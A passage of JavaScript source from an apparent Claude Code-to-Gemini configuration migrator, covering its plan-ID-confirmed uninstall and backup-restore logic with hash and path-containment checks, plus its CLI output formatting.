      const parent = path.dirname(cursor);
      if (parent === cursor) break;
      cursor = parent;
    }
  }

  const dirsToCleanup = [...dirSet.values()].sort((a, b) => {
    const depthDiff = b.split(path.sep).length - a.split(path.sep).length;
    return depthDiff !== 0 ? depthDiff : a.localeCompare(b);
  });

  filesToRemove.sort((a, b) => a.path.localeCompare(b.path));
  jsonEntryRemovals.sort((a, b) => a.file.localeCompare(b.file));
  permissionRuleRemovals.sort((a, b) => a.file.localeCompare(b.file));
  agentsLineRemovals.sort((a, b) => a.file.localeCompare(b.file));

  // Files migration overwrote are restored from their backup, not removed. The
  // dry-run has to preview them so its plan_id binds what apply will do.
  const restoreFiles = [];
  for (const rec of manifest.modified_files) {
    if (!rec || !rec.path) continue;
    const resolved = path.resolve(rec.path);
    const currentHash = isRegularFile(resolved) ? sha256Hex(fs.readFileSync(resolved)) : null;
    const backup = manifest.backups
      .flatMap((snapshot) => (Array.isArray(snapshot?.files) ? snapshot.files : []))
      .find((entry) => entry && normalizePathForCompare(entry.original) === normalizePathForCompare(resolved));
    const restorable = currentHash !== null
      && (!rec.sha256 || currentHash === rec.sha256)
      && !isHookConfigPath(resolved)
      && backup
      && isRegularFile(backup.backup);
    restoreFiles.push({
      path: resolved,
      sha256: currentHash,
      backup_path: backup?.backup || null,
      action: restorable ? 'restore' : 'manual',
      reason: restorable
        ? null
        : (currentHash === null
          ? (rec.action === 'quarantined_hooks'
            ? 'active hooks.json was quarantined during migration; re-enable manually if intended'
            : 'file is missing')
          : (rec.sha256 && currentHash !== rec.sha256
            ? 'edited after migration; restore manually'
            : (isHookConfigPath(resolved)
              ? 'hooks stay disabled; re-enable manually'
              : 'no migration backup found; restore manually'))),
    });
  }
  restoreFiles.sort((a, b) => a.path.localeCompare(b.path));

  const hashPayload = {
    mode: 'uninstall',
    restore_files: restoreFiles,
    files_to_remove: filesToRemove,
    json_entry_removals: jsonEntryRemovals.map((j) => ({
      file: j.file,
      delete_file: j.delete_file,
      next_content: j.next_content,
    })),
    permission_rule_removals: permissionRuleRemovals.map((pr) => ({
      file: pr.file,
      delete_file: pr.delete_file,
      next_content: pr.next_content,
    })),
    agents_line_removals: agentsLineRemovals.map((a) => ({
      file: a.file,
      delete_file: a.delete_file,
      next_content: a.next_content,
    })),
    dirs_to_cleanup: dirsToCleanup,
  };

  const planId = computePlanId(hashPayload);

  const plannedChanges = [
    ...filesToRemove.map((f) => ({
      type: 'remove_file',
      target: f.path,
      detail: 'Remove unmodified file created by migrator',
    })),
    ...jsonEntryRemovals.map((j) => ({
      type: j.delete_file ? 'remove_json_file' : 'remove_json_entry',
      target: j.file,
      detail: j.delete_file
        ? `Remove migrator-created ${path.basename(j.file)} (no remaining entries)`
        : `Remove ${j.removed_count} migrator entry(ies) while preserving user entries`,
    })),
    ...permissionRuleRemovals.map((pr) => ({
      type: pr.delete_file ? 'remove_permission_settings_file' : 'remove_permission_rules',
      target: pr.file,
      detail: pr.delete_file
        ? `Remove migrator-created ${path.basename(pr.file)} (no remaining settings)`
        : `Remove ${pr.removed_count} migrator-added permission rule(s) while preserving user settings`,
    })),
    ...agentsLineRemovals.map((a) => ({
      type: a.delete_file ? 'remove_agents_md' : 'remove_agents_lines',
      target: a.file,
      detail: a.delete_file
        ? 'Remove migrator-created AGENTS.md (no remaining lines)'
        : `Remove ${a.removed_count} migrator-appended CLAUDE.md reference line(s) while preserving user content`,
    })),
    ...restoreFiles.map((r) => ({
      type: r.action === 'restore' ? 'restore_file' : 'manual_restore',
      target: r.path,
      detail: r.action === 'restore'
        ? 'Restore the file migration overwrote from its backup'
        : `Restore manually: ${r.reason}`,
    })),
  ];

  return {
    paths,
    has_manifest: true,
    plan_id: planId,
    operations: {
      restore_files: restoreFiles,
      files_to_remove: filesToRemove,
      skipped_modified_files: skippedModifiedFiles,
      skipped_json_files: skippedJsonFiles,
      already_missing_files: alreadyMissingFiles,
      json_entry_removals: jsonEntryRemovals,
      permission_rule_removals: permissionRuleRemovals,
      agents_line_removals: agentsLineRemovals,
      dirs_to_cleanup: dirsToCleanup,
    },
    planned_changes: plannedChanges,
    compatibility_warnings: warnings,
  };
}

export function applyUninstallPlan(options = {}) {
  const plan = buildUninstallPlan(options);
  const providedPlanId = typeof options.planId === 'string' ? options.planId.trim().toLowerCase() : '';

  if (!providedPlanId || !PLAN_ID_PATTERN.test(providedPlanId)) {
    return {
      ok: false,
      exitCode: 1,
      error: `Refusing to --uninstall --apply without a valid 8-char hex --plan-id. Run --uninstall first to review removals, then pass --plan-id ${plan.plan_id}.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId || null,
      plan,
    };
  }

  if (providedPlanId !== plan.plan_id) {
    return {
      ok: false,
      exitCode: 1,
      error: `Uninstall Plan ID mismatch (provided: ${providedPlanId}, current: ${plan.plan_id}). Re-run --uninstall dry-run and confirm the new plan_id.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId,
      plan,
    };
  }

  if (!plan.has_manifest) {
    return {
      ok: true,
      exitCode: 0,
      plan,
      backup_dir: null,
      applied_changes: [],
    };
  }

  const { paths, operations } = plan;
  const targetsToBackup = [
    ...operations.json_entry_removals.map((j) => j.file),
    ...(operations.permission_rule_removals || []).map((pr) => pr.file),
    ...operations.agents_line_removals.map((a) => a.file),
    ...(operations.restore_files || []).filter((r) => r.action === 'restore').map((r) => r.path),
  ];
  const backupRecord = createBackupSnapshot(paths.backupsRoot, targetsToBackup, [
    paths.homeDir,
    paths.geminiConfigDir,
    path.dirname(paths.geminiCliSettingsPath),
    ...(operations.restore_files || []).map((r) => r.owning_root),
  ]);
  if (backupRecord) {
    const preManifest = loadManifest(paths.manifestPath);
    preManifest.backups.push(backupRecord);
    saveManifest(paths.manifestPath, preManifest);
  }

  const appliedChanges = [];
  const removedDirs = [];
  const restoredFiles = [];
  const manualRestores = [];

  try {

  // 1. Remove verified unmodified files
  for (const f of operations.files_to_remove) {
    unlinkWithRetrySync(f.path);
    appliedChanges.push({ type: 'remove_file', target: f.path });
  }

  // 2. Surgically update or remove JSON files (skills.json, agents.json)
  for (const j of operations.json_entry_removals) {
    if (j.delete_file) {
      unlinkWithRetrySync(j.file);
      appliedChanges.push({ type: 'remove_json_file', target: j.file });
    } else {
      atomicWriteFileSync(j.file, j.next_content);
      appliedChanges.push({ type: 'remove_json_entry', target: j.file });
    }
  }

  // 2b. Surgically update or remove AGY settings.json permission rules
  for (const pr of operations.permission_rule_removals || []) {
    if (pr.delete_file) {
      unlinkWithRetrySync(pr.file);
      appliedChanges.push({ type: 'remove_permission_settings_file', target: pr.file });
    } else {
      atomicWriteFileSync(pr.file, pr.next_content, { mode: 0o600 });
      appliedChanges.push({ type: 'remove_permission_rules', target: pr.file });
    }
  }

  // 3. Surgically update or remove AGENTS.md files
  for (const a of operations.agents_line_removals) {
    if (a.delete_file) {
      unlinkWithRetrySync(a.file);
      appliedChanges.push({ type: 'remove_agents_md', target: a.file });
    } else {
      atomicWriteFileSync(a.file, a.next_content);
      appliedChanges.push({ type: 'remove_agents_lines', target: a.file });
    }
  }

  // 4. Clean up empty tracked/plugin directories (deepest first; never delete non-empty dirs)
  for (const dir of operations.dirs_to_cleanup) {
    if (!isDirectory(dir)) continue;
    try {
      const remaining = fs.readdirSync(dir);
      if (remaining.length === 0) {
        rmdirWithRetrySync(dir);
        removedDirs.push(dir);
      }
    } catch {
      // Ignore if non-empty or already removed
    }
  }

  // 5. Restore files migration overwrote, then update or remove manifest.json
  const skippedJsonFiles = Array.isArray(operations.skipped_json_files) ? operations.skipped_json_files : [];
  const manifest = loadManifest(paths.manifestPath);
  const remainingModified = [];

  for (const rec of manifest.modified_files) {
    if (!rec || !rec.path) continue;
    const resolved = path.resolve(rec.path);
    if (!isRegularFile(resolved)) {
      if (rec.action === 'quarantined_hooks') {
        manualRestores.push({ path: resolved, reason: 'active hooks.json was quarantined during migration; re-enable manually if intended' });
      }
      continue;
    }
    const currentHash = sha256Hex(fs.readFileSync(resolved));
    if (rec.sha256 && currentHash !== rec.sha256) {
      manualRestores.push({ path: resolved, reason: 'edited after migration; restore manually' });
      remainingModified.push(rec);
      continue;
    }
    if (isHookConfigPath(resolved)) {
      manualRestores.push({ path: resolved, reason: 'hooks stay disabled in hooks.proposed.json; re-enable manually if intended' });
      remainingModified.push(rec);
      continue;
    }
    const backup = manifest.backups
      .flatMap((snapshot) => (Array.isArray(snapshot?.files) ? snapshot.files : []))
      .find((entry) => entry && normalizePathForCompare(entry.original) === normalizePathForCompare(resolved));
    if (!backup || !isRegularFile(backup.backup)) {
      manualRestores.push({ path: resolved, reason: 'no migration backup found; restore manually' });
      remainingModified.push(rec);
      continue;
    }
    const backupMode = Number.isInteger(backup.mode) ? backup.mode & 0o777 : null;
    atomicWriteFileSync(
      resolved,
      fs.readFileSync(backup.backup),
      process.platform !== 'win32' ? { mode: backupMode ?? 0o600 } : {}
    );
    restoredFiles.push(resolved);
    appliedChanges.push({ type: 'restore_file', target: resolved });
  }
  manifest.modified_files = remainingModified;

  if (operations.skipped_modified_files.length === 0 && skippedJsonFiles.length === 0 && remainingModified.length === 0) {
    unlinkWithRetrySync(paths.manifestPath);
  } else {
    const preservedFileSet = new Set(operations.skipped_modified_files.map((s) => normalizePathForCompare(s.path)));
    const preservedJsonSet = new Set(skippedJsonFiles.map((s) => normalizePathForCompare(s.file)));
    manifest.created_files = manifest.created_files.filter((f) => preservedFileSet.has(normalizePathForCompare(f.path)));
    manifest.modified_json_entries = manifest.modified_json_entries.filter((e) =>
      e && e.file && preservedJsonSet.has(normalizePathForCompare(e.file))
    );
    manifest.modified_permission_rules = manifest.modified_permission_rules.filter((e) =>
      e && e.file && preservedJsonSet.has(normalizePathForCompare(e.file))
    );
    manifest.appended_lines = [];
    manifest.created_dirs = manifest.created_dirs.filter((d) => isDirectory(d));
    saveManifest(paths.manifestPath, manifest);
  }

  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    return {
      ok: false,
      exitCode: 1,
      apply_state: 'partial',
      error: `Uninstall stopped partway: ${message}`,
      plan,
      backup_dir: backupRecord ? backupRecord.backup_dir : null,
      removed_dirs: removedDirs,
      applied_changes: appliedChanges,
    };
  }

  return {
    ok: true,
    exitCode: 0,
    plan,
    backup_dir: backupRecord ? backupRecord.backup_dir : null,
    removed_dirs: removedDirs,
    restored_files: restoredFiles,
    manual_restores: manualRestores,
    applied_changes: appliedChanges,
  };
}

// ---------------------------------------------------------------------------
// Reporting & CLI Runner
// ---------------------------------------------------------------------------

// The plan needs file contents to apply, but stdout must not carry MCP env
// secrets or auth headers. Keep hashes and metadata, drop the bytes.
function publicPlanOperations(operations) {
  const clone = JSON.parse(JSON.stringify(operations));
  for (const file of clone.files_to_write || []) {
    if (typeof file.content === 'string') {
      file.sha256 = sha256Hex(file.content);
      delete file.content;
    }
  }
  for (const removal of clone.json_entry_removals || []) delete removal.next_content;
  for (const removal of clone.permission_rule_removals || []) delete removal.next_content;
  for (const removal of clone.agents_line_removals || []) delete removal.next_content;
  return clone;
}

function shellQuote(value) {
  const s = String(value);
  // PowerShell and POSIX shells both accept a single-quoted argument; only the
  // escape for an embedded quote differs. cmd.exe is not targeted.
  if (process.platform === 'win32') return `'${s.replace(/'/g, "''")}'`;
  return `'${s.replace(/'/g, `'\\''`)}'`;
}

function buildNextCommand(options, planId, forUninstall = false) {
  const parts = ['node', shellQuote(fileURLToPath(import.meta.url))];
  if (forUninstall) parts.push('--uninstall');
  if (!forUninstall) {
    if (options.includeRepos) parts.push('--include-repos');
    if (options.includeAgents) parts.push('--include-agents');
    if (options.agentsMode && options.agentsMode !== 'convert') {
      parts.push('--agents-mode', options.agentsMode);
    }
    if (options.experimentalJsonRegistry) parts.push('--experimental-json-registry');
    if (options.includeUserMemory) parts.push('--include-user-memory');
    if (options.applyPermissions && options.applyPermissions !== 'off') {
      parts.push('--apply-permissions', options.applyPermissions);
    }
    if (options.useNativeImport) parts.push('--use-native-import');
    if (options.only) parts.push('--only', [...options.only].join(','));
    if (Array.isArray(options.projects)) {
      for (const p of options.projects) parts.push('--project', shellQuote(p));
    }
  }
  if (options.home) parts.push('--home', shellQuote(options.home));
  if (options.geminiConfig) parts.push('--gemini-config', shellQuote(options.geminiConfig));
  if (options.geminiSettings) parts.push('--gemini-settings', shellQuote(options.geminiSettings));
  if (!forUninstall && Array.isArray(options.excludes)) {
    for (const e of options.excludes) parts.push('--exclude', shellQuote(e));
  }
  if (planId) {
    parts.push('--apply', '--plan-id', planId);
  }
  return parts.join(' ');
}

const BACKUP_ID_RE = /^[A-Za-z0-9._-]+$/;

function listBackupRecords(paths) {
  const records = [];
  const seen = new Set();
  const add = (record) => {
    if (!record || typeof record !== 'object' || !record.backup_dir) return;
    const resolved = path.resolve(record.backup_dir);
    if (!isInsideRoot(path.resolve(paths.backupsRoot), resolved)) return;
    const key = normalizePathForCompare(resolved);
    if (seen.has(key)) return;
    seen.add(key);
    records.push({
      timestamp: record.timestamp || record.created_at || null,
      backup_dir: resolved,
      id: path.basename(resolved),
      roots: Array.isArray(record.roots) ? record.roots.filter((r) => typeof r === 'string') : [],
      files: Array.isArray(record.files)
        ? record.files.filter((f) => f && typeof f.original === 'string' && typeof f.backup === 'string')
        : [],
    });
  };

  const manifest = loadManifest(paths.manifestPath);
  for (const record of manifest.backups) add(record);

  if (isDirectory(paths.backupsRoot)) {
    for (const entry of fs.readdirSync(paths.backupsRoot, { withFileTypes: true })) {
      if (!entry.isDirectory()) continue;
      const dir = path.join(paths.backupsRoot, entry.name);
      try {
        const index = JSON.parse(fs.readFileSync(path.join(dir, 'backup-index.json'), 'utf8'));
        add({ ...index, backup_dir: dir, id: entry.name });
      } catch {
        // A backup directory without a readable index cannot be restored.
      }
    }
  }

  return records.sort((a, b) => String(b.timestamp || b.id).localeCompare(String(a.timestamp || a.id)));
}

function findBackupRecord(records, rawId) {
  const id = String(rawId || '').trim();
  if (!id || !BACKUP_ID_RE.test(id)) return { record: null, matches: [] };
  const matches = records.filter((record) => (
    record.id === id
    || record.timestamp === id
    || record.id.startsWith(id)
    || String(record.timestamp || '').startsWith(id)
  ));
  return { record: matches.length === 1 ? matches[0] : null, matches };
}

function buildStatusReport(options = {}) {
  const paths = resolveRuntimePaths(options);
  const manifest = loadManifest(paths.manifestPath);
  const backups = listBackupRecords(paths);
  const summaryLines = [
    `Migration status (${paths.manifestPath})`,
    `Apply state: ${manifest.apply_state || 'never applied'}`,
    `Last plan ID: ${manifest.last_plan_id || 'none'}`,
    `Created files: ${manifest.created_files.length}`,
    `Modified files: ${manifest.modified_files.length}`,
    `JSON entries: ${manifest.modified_json_entries.length}`,
    `Permission rules: ${manifest.modified_permission_rules.length}`,
    `Appended lines: ${manifest.appended_lines.length}`,
    `Backups: ${backups.length}`,
  ];
  for (const backup of backups) {
    const when = backup.timestamp || backup.id;
    summaryLines.push(`- ${backup.id} (${when}, ${backup.files.length} file(s))`);
  }
  return {
    ok: true,
    mode: 'status',
    manifest_path: paths.manifestPath,
    manifest: {
      version: manifest.version,
      created_at: manifest.created_at,
      updated_at: manifest.updated_at,
      last_plan_id: manifest.last_plan_id,
      apply_state: manifest.apply_state,
      created_files: manifest.created_files.length,
      modified_files: manifest.modified_files.length,
      created_dirs: manifest.created_dirs.length,
      modified_json_entries: manifest.modified_json_entries.length,
      modified_permission_rules: manifest.modified_permission_rules.length,
      appended_lines: manifest.appended_lines.length,
      backups: manifest.backups.length,
    },
    backups: backups.map((backup) => ({
      id: backup.id,
      timestamp: backup.timestamp,
      backup_dir: backup.backup_dir,
      file_count: backup.files.length,
    })),
    summary: summaryLines.join('\n'),
  };
}

export function buildRestorePlan(options = {}) {
  const paths = resolveRuntimePaths(options);
  const records = listBackupRecords(paths);
  const { record, matches } = findBackupRecord(records, options.restore);
  if (!record) {
    const detail = matches.length > 1
      ? `Backup ID "${options.restore}" is ambiguous: ${matches.map((m) => m.id).join(', ')}`
      : `Backup ID "${options.restore}" was not found.`;
    return {
      ok: false,
      exitCode: 1,
      error: `${detail} Run --status to list available backup IDs.`,
      available_backups: records.map((r) => r.id),
    };
  }

  const backupsRoot = canonicalAbsolutePath(paths.backupsRoot);
  // Restores are confined to the roots recorded with the backup at creation
  // time. Backups from before roots were recorded fall back to the standard
  // migration roots plus the file's own directory, which still binds the exact
  // destination into the plan ID. Every root and target is canonicalized, so a
  // symlinked parent cannot redirect the restore outside its recorded root.
  const defaultRoots = [paths.homeDir, paths.geminiConfigDir, path.dirname(paths.geminiCliSettingsPath)]
    .map((root) => canonicalAbsolutePath(root));
  const recordedRoots = (record.roots || [])
    .map((root) => path.resolve(root))
    .filter((root) => path.isAbsolute(root) && path.dirname(root) !== root);
  // A recorded root was canonical at backup time. If it now resolves through a
  // different real path, a symlinked parent changed after the backup; fail
  // closed rather than restore into the new target.
  const recordedRootsChanged = recordedRoots.some(
    (root) => normalizePathForCompare(canonicalAbsolutePath(root)) !== normalizePathForCompare(root)
  );
  const restoreRoots = recordedRoots.length > 0
    ? (recordedRootsChanged ? [] : recordedRoots)
    : defaultRoots;
  const restoreFiles = [];
  for (const file of record.files) {
    const original = path.resolve(file.original);
    const backupPath = resolveContainedRealpath(backupsRoot, path.resolve(file.backup));
    let owningRoot = null;
    let realOriginal = null;
    for (const root of restoreRoots) {
      const candidate = resolveContainedDestination(root, original);
      if (candidate) {
        owningRoot = root;
        realOriginal = candidate;
        break;
      }
    }
    if (!owningRoot && recordedRoots.length === 0) {
      const fallbackRoot = canonicalAbsolutePath(path.dirname(original));
      const candidate = resolveContainedDestination(fallbackRoot, original);
      if (candidate) {
        owningRoot = fallbackRoot;
        realOriginal = candidate;
      }
    }
    const backupContained = Boolean(backupPath) && isRegularFile(backupPath);
    const currentStat = realOriginal && isRegularFile(realOriginal) ? fs.statSync(realOriginal) : null;
    const currentHash = currentStat ? sha256Hex(fs.readFileSync(realOriginal)) : null;
    const recordedMode = Number.isInteger(file.mode) ? file.mode & 0o777 : null;
    const restoreMode = process.platform === 'win32' ? null : recordedMode ?? 0o600;
    let reason = null;
    if (!backupContained) {
      reason = 'backup file is missing or outside the migration backup directory';
    } else if (!owningRoot || !realOriginal) {
      reason = 'original path is outside the roots recorded for this backup';
    }
    restoreFiles.push({
      path: original,
      real_path: realOriginal,
      backup_path: backupPath || path.resolve(file.backup),
      owning_root: owningRoot,
      current_sha256: currentHash,
      backup_sha256: backupContained ? sha256Hex(fs.readFileSync(backupPath)) : null,
      mode: restoreMode,
      action: reason ? 'skip' : 'restore',
      reason,
    });
  }
  restoreFiles.sort((a, b) => a.path.localeCompare(b.path));

  const planId = computePlanId({
    mode: 'restore',
    backup_id: record.id,
    files: restoreFiles.map((f) => ({
      path: f.path,
      real_path: f.real_path,
      backup_path: f.backup_path,
      owning_root: f.owning_root,
      current_sha256: f.current_sha256,
      backup_sha256: f.backup_sha256,
      mode: f.mode,
      action: f.action,
    })),
  });

  const restorable = restoreFiles.filter((f) => f.action === 'restore');
  return {
    ok: true,
    paths,
    backup_id: record.id,
    backup_dir: record.backup_dir,
    plan_id: planId,
    operations: { restore_files: restoreFiles },
    planned_changes: restoreFiles.map((f) => ({
      type: f.action === 'restore' ? 'restore_file' : 'skip_restore',
      target: f.path,
      detail: f.action === 'restore'
        ? `Restore from ${record.id}`
        : `Skipped: ${f.reason}`,
    })),
    restorable_count: restorable.length,
    compatibility_warnings: [],
    manifest_path: paths.manifestPath,
  };
}

export function applyRestorePlan(options = {}) {
  const plan = buildRestorePlan(options);
  if (!plan.ok) return plan;

  const providedPlanId = typeof options.planId === 'string' ? options.planId.trim().toLowerCase() : '';
  if (!providedPlanId || !PLAN_ID_PATTERN.test(providedPlanId)) {
    return {
      ...plan,
      ok: false,
      exitCode: 1,
      error: `Refusing to --restore --apply without a valid 8-char hex --plan-id. Run --restore ${plan.backup_id} first, then pass --plan-id ${plan.plan_id}.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId || null,
    };
  }
  if (providedPlanId !== plan.plan_id) {
    return {
      ...plan,
      ok: false,
      exitCode: 1,
      error: `Restore Plan ID mismatch (provided: ${providedPlanId}, current: ${plan.plan_id}). Re-run --restore ${plan.backup_id} and confirm the new plan_id.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId,
    };
  }

  const restorable = plan.operations.restore_files.filter((f) => f.action === 'restore');
  if (restorable.length === 0) {
    return { ...plan, applied_changes: [], backup_of_restore: null };
  }

  const paths = plan.paths;
  const manifest = loadManifest(paths.manifestPath);
  const safety = createBackupSnapshot(
    paths.backupsRoot,
    restorable.map((f) => f.path),
    restorable.map((f) => f.owning_root)
  );
  if (safety) {
    manifest.backups.push(safety);
    saveManifest(paths.manifestPath, manifest);
  }

  const appliedChanges = [];
  const backupsRoot = canonicalAbsolutePath(paths.backupsRoot);
  try {
    for (const file of restorable) {
      // The plan bound the real destination root, both hashes and the file
      // mode. Re-check them now so a file changed after the plan was shown, a
      // symlinked parent, or a tampered backup index cannot redirect a write.
      if (!file.owning_root || !file.real_path) {
        throw new Error(`Refusing to restore ${file.path}: no recorded destination root`);
      }
      const owningRoot = canonicalAbsolutePath(file.owning_root);
      if (normalizePathForCompare(owningRoot) !== normalizePathForCompare(file.owning_root)) {
        throw new Error(`Refusing to restore ${file.path}: destination root changed since the plan was built`);
      }
      const realTarget = resolveContainedDestination(owningRoot, file.path);
      if (!realTarget || normalizePathForCompare(realTarget) !== normalizePathForCompare(file.real_path)) {
        throw new Error(`Refusing to restore ${file.path}: destination changed since the plan was built`);
      }
      const backupPath = resolveContainedRealpath(backupsRoot, file.backup_path);
      if (!backupPath || normalizePathForCompare(backupPath) !== normalizePathForCompare(file.backup_path)) {
        throw new Error(`Refusing to restore ${file.path}: backup path changed since the plan was built`);
      }
      if (!isRegularFile(backupPath)) {
        throw new Error(`Refusing to restore ${file.path}: backup file is missing`);
      }
      if (sha256Hex(fs.readFileSync(backupPath)) !== file.backup_sha256) {
        throw new Error(`Refusing to restore ${file.path}: backup file changed since the plan was built`);
      }
      const currentHash = isRegularFile(realTarget) ? sha256Hex(fs.readFileSync(realTarget)) : null;
      if (currentHash !== file.current_sha256) {
        throw new Error(`Refusing to restore ${file.path}: target changed since the plan was built`);
      }
      atomicWriteFileSync(
        realTarget,
        fs.readFileSync(backupPath),
        process.platform !== 'win32' && file.mode !== null && file.mode !== undefined ? { mode: file.mode } : {}
      );
      appliedChanges.push({ type: 'restore_file', target: realTarget, from: backupPath });
    }
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    return {
      ...plan,
      ok: false,
      exitCode: 1,
      apply_state: 'partial',
      error: `Restore stopped partway: ${message}`,
      applied_changes: appliedChanges,
      backup_of_restore: safety ? safety.backup_dir : null,
    };
  }

  return {
    ...plan,
    applied_changes: appliedChanges,
    backup_of_restore: safety ? safety.backup_dir : null,
  };
}

function buildRestoreCommand(options, planId) {
  const parts = ['node', shellQuote(fileURLToPath(import.meta.url)), '--restore', shellQuote(options.restore)];
  if (options.home) parts.push('--home', shellQuote(options.home));
  if (options.geminiConfig) parts.push('--gemini-config', shellQuote(options.geminiConfig));
  if (options.geminiSettings) parts.push('--gemini-settings', shellQuote(options.geminiSettings));
  if (planId) parts.push('--apply', '--plan-id', planId);
  return parts.join(' ');
}

function shouldUseHumanOutput(options) {
  return !options.json && (options.human || Boolean(process.stdout.isTTY));
}

function formatHumanEnvelope(envelope) {
  const lines = [];
  if (envelope.ok === false) {
    lines.push(`Error: ${envelope.error || 'migration failed'}`);
    if (envelope.next_command) lines.push(`Next: ${envelope.next_command}`);
    return `${lines.join('\n')}\n`;
  }
  if (envelope.mode === 'status') {
    lines.push(envelope.summary);
    return `${lines.join('\n')}\n`;
  }
  if (envelope.summary) lines.push(envelope.summary);
  const changes = Array.isArray(envelope.planned_changes) ? envelope.planned_changes : [];
  if (changes.length > 0) {
    lines.push(`Planned changes (${changes.length}):`);
    for (const change of changes.slice(0, 50)) {
      lines.push(`- ${change.type}: ${change.target}${change.detail ? ` — ${change.detail}` : ''}`);
    }
    if (changes.length > 50) lines.push(`- ... and ${changes.length - 50} more`);
  }
  const applied = Array.isArray(envelope.applied_changes) ? envelope.applied_changes : [];
  if (applied.length > 0) {
    lines.push(`Applied changes (${applied.length}):`);
    for (const change of applied.slice(0, 50)) {
      lines.push(`- ${change.type}: ${change.target}`);
    }
    if (applied.length > 50) lines.push(`- ... and ${applied.length - 50} more`);
  }
  const warnings = envelope.compatibility_warnings || [];
  if (warnings.length > 0) {
    lines.push(`Warnings (${warnings.length}):`);
    for (const warning of warnings.slice(0, 20)) {
      lines.push(`- [${warning.category || 'warning'}] ${warning.message || ''}`);
    }
  }
  if (Array.isArray(envelope.you_check) && envelope.you_check.length > 0) {
    lines.push(`Review items (${envelope.you_check.length}):`);
    for (const item of envelope.you_check.slice(0, 20)) {
      lines.push(`- ${item.message || item.target || JSON.stringify(item)}`);
    }
  }
  if (envelope.next_command) lines.push(`Next: ${envelope.next_command}`);
  return `${lines.join('\n')}\n`;
}

function renderMigrationOutput(envelope, options) {
  return shouldUseHumanOutput(options)
    ? formatHumanEnvelope(envelope)
    : `${JSON.stringify(envelope, null, 2)}\n`;
}

function formatMigrateSummary(mode, plan, applyResult, options) {
  const lines = [];
  if (mode === 'dry-run') {
    lines.push(`Migration DRY-RUN complete (plan_id: ${plan.plan_id}). No files were modified.`);
    lines.push(`Planned changes: ${plan.planned_changes.length} (unchanged: ${plan.unchanged.length})`);
    if (plan.compatibility_warnings.length > 0) {
      lines.push(`Compatibility warnings: ${plan.compatibility_warnings.length}`);
    }
    if (plan.you_check.length > 0) {
      lines.push(`Items for your review (you_check): ${plan.you_check.length}`);
    }
    if (plan.stays_behind.length > 0) {
      lines.push(`Stays behind untouched: ${plan.stays_behind.length} category(ies)`);
    }
    if (plan.planned_changes.length > 0) {
      lines.push(`To apply after review: ${buildNextCommand(options, plan.plan_id, false)}`);
    } else {
      lines.push('Nothing to change; all compatible Claude Code assets are already migrated or absent.');
    }
  } else {
    lines.push(`Migration APPLIED (plan_id: ${plan.plan_id}).`);
    lines.push(`Applied changes: ${applyResult.applied_changes.length}`);
    if (applyResult.backup_dir) {
      lines.push(`Backup snapshot: ${applyResult.backup_dir} (${toFileUri(applyResult.backup_dir)})`);
    }
    lines.push(`Manifest recorded at: ${plan.paths.manifestPath}`);
    lines.push(`To preview surgical rollback: ${buildNextCommand(options, null, true)}`);
  }
  return lines.join('\n');
}

function formatUninstallSummary(mode, plan, applyResult, options) {
  const lines = [];
  if (!plan.has_manifest) {
    lines.push(`No migration manifest found at ${plan.paths.manifestPath}; nothing to uninstall.`);
    return lines.join('\n');
  }
  if (mode === 'uninstall-dry-run') {
    lines.push(`Uninstall DRY-RUN complete (plan_id: ${plan.plan_id}). No files were modified.`);
    lines.push(`Planned removals/edits: ${plan.planned_changes.length}`);
    if (plan.operations.skipped_modified_files.length > 0) {
      lines.push(
        `Preserved user-modified files (will NOT be deleted): ${plan.operations.skipped_modified_files.length}`
      );
    }
    lines.push(`To execute rollback after review: ${buildNextCommand(options, plan.plan_id, true)}`);
  } else {
    lines.push(`Uninstall APPLIED (plan_id: ${plan.plan_id}).`);
    lines.push(`Executed rollback actions: ${applyResult.applied_changes.length}`);
    if (applyResult.removed_dirs && applyResult.removed_dirs.length > 0) {
      lines.push(`Removed empty directories: ${applyResult.removed_dirs.length}`);
    }
    if (plan.operations.skipped_modified_files.length > 0) {
      lines.push(`Preserved user-modified files: ${plan.operations.skipped_modified_files.length}`);
    }
    if (applyResult.backup_dir) {
      lines.push(`Pre-uninstall backup: ${applyResult.backup_dir}`);
    }
  }
  return lines.join('\n');
}

export function runMigrate(argv = process.argv.slice(2)) {
  let options;
  try {
    options = parseCliArgs(argv);
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    return {
      exitCode: 1,
      stdout: `${JSON.stringify({ ok: false, error: message, summary: `Error: ${message}\nRun with --help for usage.` }, null, 2)}\n`,
    };
  }

  if (options.help) {
    return { exitCode: 0, stdout: USAGE_TEXT };
  }

  try {
    if (options.status) {
      return { exitCode: 0, stdout: renderMigrationOutput(buildStatusReport(options), options) };
    }

    if (options.restore) {
      if (!options.apply) {
        const plan = buildRestorePlan(options);
        if (!plan.ok) {
          return {
            exitCode: plan.exitCode,
            stdout: renderMigrationOutput({
              ok: false,
              mode: 'restore-dry-run',
              error: plan.error,
              available_backups: plan.available_backups,
            }, options),
          };
        }
        const envelope = {
          ok: true,
          mode: 'restore-dry-run',
          backup_id: plan.backup_id,
          plan_id: plan.plan_id,
          summary: `Restore DRY-RUN for backup ${plan.backup_id}: ${plan.restorable_count} file(s) restorable, ${plan.planned_changes.length - plan.restorable_count} skipped.`,
          planned_changes: plan.planned_changes,
          backup_dir: plan.backup_dir,
          manifest_path: plan.manifest_path,
          compatibility_warnings: plan.compatibility_warnings,
          next_command: plan.restorable_count > 0 ? buildRestoreCommand(options, plan.plan_id) : null,
        };
        return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
      }

      const result = applyRestorePlan(options);
      if (!result.ok) {
        const failure = {
          ok: false,
          mode: 'restore-apply',
          error: result.error,
          expected_plan_id: result.expected_plan_id,
          provided_plan_id: result.provided_plan_id,
          summary: result.error,
        };
        if (result.apply_state === 'partial') {
          failure.apply_state = 'partial';
          failure.applied_changes = result.applied_changes;
          failure.backup_of_restore = result.backup_of_restore;
        } else if (result.plan_id) {
          failure.plan_id = result.plan_id;
          failure.next_command = buildRestoreCommand(options, result.plan_id);
        }
        return { exitCode: result.exitCode, stdout: renderMigrationOutput(failure, options) };
      }
      const envelope = {
        ok: true,
        mode: 'restore-apply',
        backup_id: result.backup_id,
